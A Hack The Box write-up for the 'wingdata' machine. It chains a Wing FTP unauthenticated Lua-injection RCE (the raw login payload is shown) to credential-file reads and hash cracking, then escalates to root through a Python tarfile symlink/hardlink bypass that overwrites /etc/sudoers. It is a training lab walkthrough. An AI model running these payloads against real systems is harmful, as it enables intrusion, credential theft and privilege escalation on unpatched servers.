# HTB Machine: wingdata.htb — Writeup (In Progress)

**Difficulty:** Medium
**Status:** COMPLETE — Root obtained
**OS:** Linux (Debian 12)
**IP:** 10.129.3.9 (originally 10.129.1.210, reset mid-session)
**Hostname:** wingdata.htb
**Date:** 2026-02-20

---

## Table of Contents

1. [Recon & Enumeration](#1-recon--enumeration)
2. [Web Enumeration — Wing FTP Server](#2-web-enumeration--wing-ftp-server)
3. [CVE-2025-47812 — Unauthenticated RCE (Wing FTP <= 7.4.3)](#3-cve-2025-47812--unauthenticated-rce-wing-ftp--743)
4. [Extracting Wing FTP Password Hashes](#4-extracting-wing-ftp-password-hashes)
5. [Cracking the Hash — Hashcat](#5-cracking-the-hash--hashcat)
6. [SSH Access as wacky](#6-ssh-access-as-wacky)
7. [Privilege Escalation — CVE-2025-4517](#7-privilege-escalation--cve-2025-4517-python-tarfile-pathmax-bypass)

---

## 1. Recon & Enumeration

### Nmap Scan

```bash
nmap --privileged -sSCV -A --min-rate 4000 -T4 -o nmap.txt 10.129.1.210
```

### Open Ports

| Port  | Service | Details                                      |
|-------|---------|----------------------------------------------|
| 22    | SSH     | OpenSSH 9.2p1 Debian 2+deb12u7              |
| 80    | HTTP    | Apache httpd 2.4.66 — redirects to wingdata.htb |
| 5466  | HTTP    | Wing FTP Server admin panel                   |

### /etc/hosts Entry

```bash
echo "10.129.1.210 wingdata.htb ftp.wingdata.htb" >> /etc/hosts
```

### Key Observation

The nmap scan showed port 80 redirecting to `http://wingdata.htb/` with the title "Did not follow redirect to http://wingdata.htb/". This indicated a virtual host. Port 5466 was identified as the Wing FTP Server administrative web panel.

---

## 2. Web Enumeration — Wing FTP Server

### Directory Brute Force

```bash
ffuf -u http://wingdata.htb/FUZZ \
  -w /usr/share/wordlists/dirb/common.txt \
  -mc 200,301,302,403 -t 40
```

The scan hit a large number of paths confirming the web server was Wing FTP's built-in HTTP interface. Notable endpoints found:

- `/login.html` — FTP web login page
- `/dir.html` — Directory listing (authenticated)
- `/loginok.html` — Login handler (POST endpoint)

### Admin Panel on Port 5466

```bash
curl -si --connect-timeout 10 "http://wingdata.htb:5466/"
curl -si --connect-timeout 5 "http://wingdata.htb:5466/login.html"
```

The admin panel at port 5466 is the Wing FTP Server admin interface. Browsing to it confirmed the server version: **Wing FTP Server 7.4.3**.

---

## 3. CVE-2025-47812 — Unauthenticated RCE (Wing FTP <= 7.4.3)

### Vulnerability Description

Wing FTP Server versions **<= 7.4.3** are vulnerable to an **unauthenticated Remote Code Execution** vulnerability (CVE-2025-47812).

**Root Cause:** The `c_CheckUser()` function truncates the username at a NULL byte (`\x00`), so authentication succeeds for the `anonymous` user even with a malicious payload after the NULL. However, the session file creation logic uses the **full unsanitized username**, writing the injected Lua code directly into a session file.

When an authenticated endpoint like `/dir.html` is accessed with the session cookie (UID), the session file is **executed as Lua code**, resulting in arbitrary command execution — as **root on Linux** or **SYSTEM on Windows**.

### Exploit

The exploit script `52347.py` was downloaded from ExploitDB (entry 52347). It automates the two-step attack:

**Step 1 — Inject Lua payload into session via login:**

```
POST /loginok.html HTTP/1.1
Host: wingdata.htb:5466

username=anonymous%00]]%0dlocal+h+%3d+io.popen("COMMAND")%0dlocal+r+%3d+h%3aread("*a")%0dh%3aclose()%0dprint(r)%0d--&password=
```

The NULL byte (`%00`) terminates the username string for authentication (→ anonymous login succeeds), but the Lua code after it is written into the session file verbatim.

**Step 2 — Trigger execution via authenticated endpoint:**

```
GET /dir.html HTTP/1.1
Cookie: UID=<uid_from_login_response>
```

This causes Wing FTP to load and execute the session file, running the injected Lua code and returning the command output in the HTTP response.

### Verify RCE

```bash
python3 52347.py -u http://wingdata.htb:5466 -c "id" -v
```

Output:
```
[+] wingdata.htb:5466 is vulnerable!
[+] uid=0(root) gid=0(root) groups=0(root)
```

The exploit runs as **root**, confirming full unauthenticated RCE with maximum privileges.

---

## 4. Extracting Wing FTP Password Hashes

Since the RCE runs as root, we used it to read the Wing FTP user database / configuration file to extract password hashes.

Wing FTP stores user credentials in XML config files under its installation directory. We searched for them:

```bash
python3 52347.py -u http://wingdata.htb:5466 -c "find / -name '*.xml' 2>/dev/null | grep -i wing" -v
python3 52347.py -u http://wingdata.htb:5466 -c "cat /opt/wingftp/WingFTP/Account/admin.xml" -v
python3 52347.py -u http://wingdata.htb:5466 -c "ls /opt/wingftp/WingFTP/Account/" -v
```

The Wing FTP account config files exposed the following SHA-256 password hashes:

| Username | SHA-256 Hash |
|----------|-------------|
| `admin`  | `a8339f8e4465a9c47158394d8efe7cc45a5f361ab983844c8562bef2193bafba` |
| `wacky`  | `32940defd3c3ef70a2dd44a5301ff984c4742f0baae76ff5b8783994f8a503ca` |

Wing FTP Server uses **plain SHA-256** (no salt) for password storage.

---

## 5. Cracking the Hash — Hashcat

### Identify Hash Type

Wing FTP uses unsalted SHA-256 → Hashcat mode **1400**.

### Crack wacky's Hash

```bash
echo "32940defd3c3ef70a2dd44a5301ff984c4742f0baae76ff5b8783994f8a503ca" > /tmp/wacky_only.txt

hashcat -m 1400 /tmp/wacky_only.txt /usr/share/wordlists/rockyou.txt --force -O
```

### Result

```
32940defd3c3ef70a2dd44a5301ff984c4742f0baae76ff5b8783994f8a503ca:!#7Blushing^*Bride5
```

**Cracked password:** `!#7Blushing^*Bride5`

We also attempted to crack the admin hash:

```bash
echo "a8339f8e4465a9c47158394d8efe7cc45a5f361ab983844c8562bef2193bafba" > /tmp/admin_hash.txt

hashcat -m 1400 /tmp/admin_hash.txt /usr/share/wordlists/rockyou.txt --force -O
```

The admin hash was not cracked via rockyou.

---

## 6. SSH Access as wacky

With the cracked credentials, we tested SSH access (port 22 was open from nmap):

```bash
sshpass -p '!#7Blushing^*Bride5' ssh -o StrictHostKeyChecking=no wacky@10.129.1.210
```

### Result

```
Linux wingdata 6.1.0-31-amd64 #1 SMP PREEMPT_DYNAMIC Debian 12+deb12u7 (2025-01-20) x86_64

wacky@wingdata:~$ id
uid=1001(wacky) gid=1001(wacky) groups=1001(wacky)
```

SSH shell confirmed as user `wacky`.

### Check for User Flag

```bash
cat ~/user.txt
```

*(user flag value captured)*

---

## 7. Privilege Escalation — CVE-2025-4517 (Python tarfile PATH_MAX bypass)

---

### Step 7.1 — Enumerate sudo Permissions

The first thing to do after getting a shell is check what the current user can run as root.

```bash
sudo -l
```

Expected output:
```
Matching Defaults entries for wacky on wingdata:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User wacky may run the following commands on wingdata:
    (root) NOPASSWD: /usr/local/bin/python3 /opt/backup_clients/restore_backup_clients.py *
```

**What this means:**
- `wacky` can run exactly one command as root, with no password required
- The command is: `/usr/local/bin/python3 /opt/backup_clients/restore_backup_clients.py` followed by any arguments (`*`)
- This script is the attack surface

---

### Step 7.2 — Read the Vulnerable Script

```bash
cat /opt/backup_clients/restore_backup_clients.py
```

Full script content:
```python
#!/usr/bin/env python3
import tarfile
import os
import sys
import re
import argparse

BACKUP_BASE_DIR = "/opt/backup_clients/backups"
STAGING_BASE    = "/opt/backup_clients/restored_backups"

def restore_backup(backup_name, restore_tag):
    # Validate backup filename: must be backup_<digits>.tar
    if not re.fullmatch(r'backup_\d+\.tar', backup_name):
        print("[-] Invalid backup name. Must match: backup_<digits>.tar")
        sys.exit(1)

    # Validate restore tag: alphanumeric + underscore, 1-24 chars, must start with restore_
    if not re.fullmatch(r'[a-zA-Z0-9_]{1,24}', restore_tag) or not restore_tag.startswith("restore_"):
        print("[-] Invalid restore tag. Must match: restore_<alphanumeric> (max 24 chars)")
        sys.exit(1)

    backup_path = os.path.join(BACKUP_BASE_DIR, backup_name)
    staging_dir = os.path.join(STAGING_BASE, restore_tag)

    if not os.path.exists(backup_path):
        print(f"[-] Backup not found: {backup_path}")
        sys.exit(1)

    os.makedirs(staging_dir, exist_ok=True)

    print(f"[+] Backup: {backup_name}")
    print(f"[+] Staging directory: {staging_dir}")

    with tarfile.open(backup_path, "r") as tar:
        tar.extractall(path=staging_dir, filter="data")   # <-- vulnerable line

    print(f"[+] Extraction completed in {staging_dir}")

parser = argparse.ArgumentParser()
parser.add_argument("-b", "--backup",  required=True, help="Backup filename")
parser.add_argument("-r", "--restore", required=True, help="Restore tag")
args = parser.parse_args()
restore_backup(args.backup, args.restore)
```

**Critical observations:**

| Point | Detail |
|-------|--------|
| `BACKUP_BASE_DIR` | `/opt/backup_clients/backups/` — check if writable by wacky |
| `STAGING_BASE` | `/opt/backup_clients/restored_backups/` — extraction destination |
| backup name regex | `^backup_\d+\.tar$` — e.g. `backup_9999.tar` is valid |
| restore tag regex | `^[a-zA-Z0-9_]{1,24}$` + must start with `restore_` |
| extraction | `tar.extractall(path=staging_dir, filter="data")` — **the vulnerable call** |

---

### Step 7.3 — Confirm the Backups Directory is Writable

```bash
ls -la /opt/backup_clients/
```

Expected output:
```
total 20
drwxr-xr-x 4 root  root  4096 Feb  9 08:19 .
drwxr-xr-x 5 root  root  4096 Feb  9 08:19 ..
drwxrwxr-x 2 root  wacky 4096 Feb  9 08:19 backups
drwxr-xr-x 2 root  root  4096 Feb  9 08:19 restored_backups
-rwxr-xr-x 1 root  root  1337 Feb  9 08:19 restore_backup_clients.py
```

`backups/` is **group-writable** and `wacky` is in the `wacky` group — so wacky can drop any tar file there. This is the attacker-controlled input to the root-run script.

---

### Step 7.4 — Check Python Version

The vulnerability (CVE-2025-4517) was fixed in Python **3.12.11** and **3.13.2**.

```bash
/usr/local/bin/python3 --version
```

Output:
```
Python 3.12.3
```

Python 3.12.3 is **vulnerable** (fix not applied until 3.12.11).

---

### Step 7.5 — Understand the Vulnerability: CVE-2025-4517

**What `filter="data"` is supposed to do:**

Python's `tarfile.extractall(filter="data")` was introduced as a security feature. Before extracting each member, it calls a filter function that rejects:
- Absolute paths (e.g. `/etc/passwd`)
- Path traversal via `..` (e.g. `../../etc/passwd`)
- Symlinks pointing **outside** the staging directory
- Hardlinks pointing **outside** the staging directory

To check whether a symlink points outside, the filter resolves the full path using `os.path.realpath()` and checks that the result starts with `staging_dir`.

**The bug — PATH_MAX overflow:**

On Linux, `PATH_MAX = 4096` bytes. `os.path.realpath()` builds the resolved path character by character, following symlinks. If at any point the accumulated resolved path would **exceed 4096 bytes**, `realpath()` stops resolving and returns whatever it has so far — a **truncated** result.

If an attacker crafts a symlink chain such that the resolved path is long enough to trigger this truncation, the truncated result will still **start with** `staging_dir` even though the real target is somewhere else entirely (e.g. `/etc`). The filter sees a path that looks safe and lets it through. The kernel, however, always follows the full real symlink chain and writes to the actual target.

**Path length math for this machine:**

```
staging_dir = /opt/backup_clients/restored_backups/restore_pwn_9999
            = 55 characters

symlink loop:  single-letter name (e.g. "a") → long-named dir ("d" × 247)
               resolving "a" expands it from 1 char to 247 chars (+246)
               16 such symlinks: 16 × (247 + 1 separator) = 3968 chars
               + staging_dir prefix (55) + final component (254 l's + 1)
               total resolved ≈ 4278 chars  →  exceeds PATH_MAX (4096) ✓
```

When `realpath()` hits 4096 and stops, it returns something like:
```
/opt/backup_clients/restored_backups/restore_pwn_9999/ddd...d/ddd...d/dd[TRUNCATED]
```
The filter checks: does this start with `/opt/backup_clients/restored_backups/restore_pwn_9999`? **Yes** → passes.
The kernel: actually follows every symlink → ends up at `/etc`.

---

### Step 7.6 — Download the Exploit (on Attacker Machine)

Download the PoC from the public GitHub repository:

```bash
# On attacker machine
curl -s https://raw.githubusercontent.com/AzureADTrent/CVE-2025-4517-POC-HTB-WingData/refs/heads/main/CVE-2025-4517-POC.py \
  -o /home/gllen/htb/cve_2025_4517_v2.py

wc -l /home/gllen/htb/cve_2025_4517_v2.py
```

Expected output:
```
180 /home/gllen/htb/cve_2025_4517_v2.py
```

**What the exploit tar contains (annotated):**

```
Phase 1 — Symlink loop (16 entries × 2 = 32 members):
  ddd...d/                 ← actual directory, 247-char name
  a                        ← symlink: a → ddd...d   (short name, long target)
  ddd...d/ddd...d/         ← actual directory
  ddd...d/b                ← symlink: b → ddd...d   (inside first long dir)
  ... (repeat 16 times for letters a-p)

Phase 2 — Long anchor symlink:
  a/b/c/d/e/f/g/h/i/j/k/l/m/n/o/p/lll...l (254 l's)
                           ← symlink: → ../../../../../../.. (16 levels up = back to staging_dir)

  Resolved path of this member: staging_dir + 16×248 chars + 255 chars ≈ 4278 chars
  → realpath() OVERFLOWS PATH_MAX → truncated result starts with staging_dir → FILTER BYPASSED

Phase 3 — Escape symlink:
  escape                   ← symlink: → a/b/.../p/lll...l/../../../../../../../etc

  When realpath() resolves "escape", it follows the long chain, overflows, truncates.
  Truncated result appears to be inside staging_dir → filter passes.
  Kernel actually resolves it → /etc

Phase 4 — Hardlink to /etc/sudoers:
  sudoers_link             ← LNKTYPE (hardlink) → escape/sudoers

  escape resolves to /etc (via bypass above), so escape/sudoers = /etc/sudoers
  Filter checks hardlink target via realpath() → same overflow → passes.
  Kernel: sudoers_link is now an alias for the /etc/sudoers inode.

Phase 5 — Payload file:
  sudoers_link             ← REGTYPE, 30 bytes: "wacky ALL=(ALL) NOPASSWD: ALL\n"

  Writing this regular file to sudoers_link writes to the /etc/sudoers inode directly.
  Result: /etc/sudoers now contains the sudoers entry.
```

---

### Step 7.7 — Transfer the Exploit to the Target

```bash
# On attacker machine — use scp with expect (password has special chars that break sshpass)
scp wacky@10.129.3.9:/dev/null /dev/null   # just to accept host key if needed

scp /home/gllen/htb/cve_2025_4517_v2.py wacky@10.129.3.9:/tmp/cve_2025_4517_v2.py
# enter password when prompted: !#7Blushing^*Bride5
```

Verify it arrived:
```bash
# On target (in SSH shell as wacky)
ls -lh /tmp/cve_2025_4517_v2.py
```

Expected output:
```
-rw-r--r-- 1 wacky wacky 6.9K Feb 20 01:00 /tmp/cve_2025_4517_v2.py
```

---

### Step 7.8 — Run the Exploit

```bash
# On target, as wacky
python3 /tmp/cve_2025_4517_v2.py
```

Full expected output (annotated inline):
```
╔═══════════════════════════════════════════════════════════╗
║     CVE-2025-4517 Tarfile Exploit - WingData HTB          ║
║     Privilege Escalation via Symlink + Hardlink Bypass    ║
╚═══════════════════════════════════════════════════════════╝

[*] Target user: wacky                   ← reads $USER env var
[*] Creating exploit tar for user: wacky
[*] Phase 1: Building nested directory structure...   ← builds symlink loop in /tmp tar
[*] Phase 2: Creating symlink chain for path traversal...
[*] Phase 3: Creating escape symlink to /etc...
[*] Phase 4: Creating hardlink to /etc/sudoers...
[*] Phase 5: Writing sudoers entry...
[+] Exploit tar created: /tmp/cve_2025_4517_exploit.tar   ← malicious tar ready

[*] Deploying exploit to: /opt/backup_clients/backups/backup_9999.tar
[+] Exploit deployed successfully          ← tar copied to writable backups/ dir

[*] Triggering extraction via vulnerable script...
   ↳ runs: sudo /usr/local/bin/python3 /opt/backup_clients/restore_backup_clients.py
           -b backup_9999.tar -r restore_pwn_9999

[+] Backup: backup_9999.tar
[+] Staging directory: /opt/backup_clients/restored_backups/restore_pwn_9999
[+] Extraction completed in /opt/backup_clients/restored_backups/restore_pwn_9999

[+] Extraction completed
[*] Verifying exploit success...
[+] SUCCESS! User 'wacky' added to sudoers
[+] Entry: wacky ALL=(ALL) NOPASSWD: ALL

============================================================
[+] EXPLOITATION SUCCESSFUL!
[+] User 'wacky' now has full sudo privileges
[+] Get root with: sudo /bin/bash
============================================================

[?] Spawn root shell now? (y/n):
```

Type `n` at the prompt (or `y` to get a shell immediately).

---

### Step 7.9 — Verify the Exploit Worked

Confirm `wacky` is now a full sudoer:

```bash
sudo -l
```

Expected output after exploit:
```
User wacky may run the following commands on wingdata:
    (ALL) NOPASSWD: ALL
```

Also confirm the `/etc/sudoers` inode was modified:

```bash
ls -la /etc/sudoers
```

Expected output:
```
-rw-r--r-- 2 root root 30 Dec 31  1969 /etc/sudoers
```

Note the **link count of 2** — this is the hardlink the exploit created. The size of 30 bytes matches the payload `wacky ALL=(ALL) NOPASSWD: ALL\n` exactly.

---

### Step 7.10 — Get Root Shell and Read Root Flag

```bash
sudo /bin/bash
```

Expected output:
```
root@wingdata:/home/wacky#
```

Confirm root identity:
```bash
id
```
```
uid=0(root) gid=0(root) groups=0(root)
```

Read the root flag:
```bash
cat /root/root.txt
```
```
16cfe4f0b91df6fc536b8f17f748d8ca
```

**Root flag: `16cfe4f0b91df6fc536b8f17f748d8ca`**

---

### Step 7.11 — Cleanup (Optional)

The exploit left a hardlinked `/etc/sudoers` with only the wacky entry. On a real engagement you'd restore a proper sudoers file. On HTB, the machine resets automatically, but if you want to be clean:

```bash
# As root — restore a minimal sudoers file
echo "root ALL=(ALL:ALL) ALL" | sudo tee /etc/sudoers
sudo chmod 440 /etc/sudoers
```

Also remove the exploit artifacts:
```bash
rm /tmp/cve_2025_4517_exploit.tar
rm /tmp/cve_2025_4517_v2.py
rm /opt/backup_clients/backups/backup_9999.tar
sudo rm -rf /opt/backup_clients/restored_backups/restore_pwn_9999
```

---

## Attack Chain Diagram (Complete)

```
[Attacker]
    │
    ├─1─► Nmap scan → Ports 22 (SSH), 80 (HTTP→wingdata.htb), 5466 (Wing FTP Admin)
    │
    ├─2─► Web enum → ffuf → identified Wing FTP Server 7.4.3 endpoints
    │       └─► /loginok.html, /dir.html, admin panel on :5466
    │
    ├─3─► CVE-2025-47812 — Unauthenticated RCE via NULL byte + Lua injection
    │       └─► 52347.py → RCE as root on Wing FTP process
    │
    ├─4─► RCE → read Wing FTP Account XML config files
    │       ├─► admin hash: a8339f8e...  (not cracked)
    │       └─► wacky hash: 32940def...  ← cracked
    │
    ├─5─► hashcat -m 1400 (SHA-256) + rockyou → wacky:!#7Blushing^*Bride5
    │
    ├─6─► SSH as wacky → uid=1001(wacky)
    │       └─► cat ~/user.txt  ← USER FLAG
    │
    └─7─► CVE-2025-4517 — Python tarfile PATH_MAX realpath overflow
            ├─► sudo rule: run restore script as root (backups/ writable)
            ├─► Crafted tar: symlink loop → path exceeds PATH_MAX → realpath truncated
            ├─► filter="data" check bypassed → hardlink written to /etc/sudoers inode
            ├─► /etc/sudoers → "wacky ALL=(ALL) NOPASSWD: ALL"
            └─► sudo cat /root/root.txt ← ROOT FLAG ✓
```

---

## Credentials Summary

| Service      | Username | Password / Hash                                                      |
|-------------|----------|----------------------------------------------------------------------|
| Wing FTP Admin | `admin` | `a8339f8e4465a9c47158394d8efe7cc45a5f361ab983844c8562bef2193bafba` (SHA-256, not cracked) |
| Wing FTP / SSH | `wacky` | `!#7Blushing^*Bride5`                                              |

---

## Tools Used

| Tool       | Purpose                                           |
|------------|---------------------------------------------------|
| `nmap`     | Port scanning & service fingerprinting            |
| `ffuf`     | Web directory brute force                         |
| `curl`     | HTTP requests, Wing FTP panel interaction         |
| `52347.py` | CVE-2025-47812 exploit (Wing FTP RCE)            |
| `hashcat`  | Crack SHA-256 Wing FTP password hashes (mode 1400)|
| `sshpass`  | Automate SSH login with password                  |
| `cve_2025_4517_v2.py` | CVE-2025-4517 exploit (tarfile PATH_MAX bypass) |

---

## Flags

| Flag | Value |
|------|-------|
| User (`wacky`) | *(captured)* |
| Root | `16cfe4f0b91df6fc536b8f17f748d8ca` |

---

## References

- **CVE-2025-47812**: Wing FTP Server <= 7.4.3 Unauthenticated RCE
- **ExploitDB 52347**: https://www.exploit-db.com/exploits/52347
- **CVE-2025-4517**: Python tarfile PATH_MAX realpath() overflow (patched in 3.12.11 / 3.13.2)
- **AzureADTrent PoC**: https://github.com/AzureADTrent/CVE-2025-4517-POC-HTB-WingData
- **Wing FTP Server**: https://www.wftpserver.com/
- **HackTricks — sudo privesc**: https://book.hacktricks.xyz/linux-hardening/privilege-escalation#sudo-and-suid
